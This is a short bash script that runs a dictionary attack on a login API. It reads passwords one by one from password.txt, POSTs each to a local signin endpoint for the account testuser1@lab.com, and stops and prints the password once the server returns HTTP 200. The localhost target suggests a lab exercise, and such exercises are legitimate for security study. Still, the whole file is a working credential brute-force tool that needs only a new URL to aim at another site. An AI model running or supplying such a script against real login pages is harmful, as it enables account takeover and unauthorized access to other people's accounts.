#!/bin/bash



while read -r password; do

status_code=$(curl -s -o /dev/null -w "%{http_code}" -X POST http://127.0.0.1:8000/api/auth/signin \
  -H "Content-Type: application/json" \
  -d "{\"email\":\"testuser1@lab.com\",\"password\":\"$password\"}")


if [ "$status_code" == 200 ]; then

    echo "password found"
    echo "$password"
    break
else
    echo "password try $password.."
    echo "site res :: $status_code"
fi

done < password.txt



